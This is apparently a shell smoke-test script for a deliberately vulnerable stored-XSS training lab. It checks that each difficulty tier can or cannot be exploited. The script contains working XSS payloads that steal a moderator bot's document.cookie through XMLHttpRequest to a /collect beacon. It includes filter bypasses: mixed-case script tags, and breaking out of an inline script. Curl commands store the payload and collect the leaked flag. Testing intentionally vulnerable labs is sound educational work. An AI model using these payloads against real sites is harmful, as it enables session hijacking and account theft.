# Smoke test for lab 07 — Stored XSS. Sourced by labs/smoke-test.sh.
#
# The exploit is end-to-end and STORED: POST a message whose body carries an XSS
# payload (POST /api/comments), summon the moderator bot to review the queue (POST
# /api/review — it opens the fixed /board page carrying the flag cookie), then read the
# value its browser beacons back from /api/collected. No attacker URL: the payload
# fires purely because it was persisted and re-rendered.
# low/medium/high must capture the injected flag; impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker/sibling payload at a stronger tier must NOT execute.
#   medium: the plain lowercase <script> low-trick is stripped.
#   high:   the medium mixed-case <script> is dead (body is entity-encoded).
SMOKE_NEG="medium high"

# The exfil primitive (jsdom has no fetch and won't load a detached Image, but XHR
# works): steal the moderator's document.cookie to the /collect beacon listener.
XHR="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"

# Store a message, trigger the moderator bot, then return any leaked FLAG.
_xss_try() { # base_url message_payload
  local B="$1" msg="$2"
  curl -s -o /dev/null -X POST "$B/api/comments" \
    -H 'content-type: application/json' \
    --data "$(node -e 'process.stdout.write(JSON.stringify({author:"guest",message:process.argv[1]}))' "$msg")"
  curl -s -o /dev/null -X POST "$B/api/review" -H 'content-type: application/json' --data '{}'
  curl -s "$B/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}

smoke_solve() { # base_url level
  local B="$1" level="$2" q
  case "$level" in
    low)             q="<script>${XHR}</script>" ;;
    medium)          q="<ScRiPt>${XHR}</ScRiPt>" ;;            # mixed case → case-sensitive strip misses it
    high|impossible) q="</script><script>${XHR}</script>" ;;   # break out of the hydration <script>
  esac
  _xss_try "$B" "$q"
}

smoke_block() { # base_url level  — payload that MUST be blocked at this tier
  local B="$1" level="$2" q
  case "$level" in
    medium) q="<script>${XHR}</script>" ;;                      # low trick, stripped (lowercase)
    high)   q="<ScRiPt>${XHR}</ScRiPt>" ;;                      # medium trick, dead in entity-encoded body
  esac
  _xss_try "$B" "$q"
}
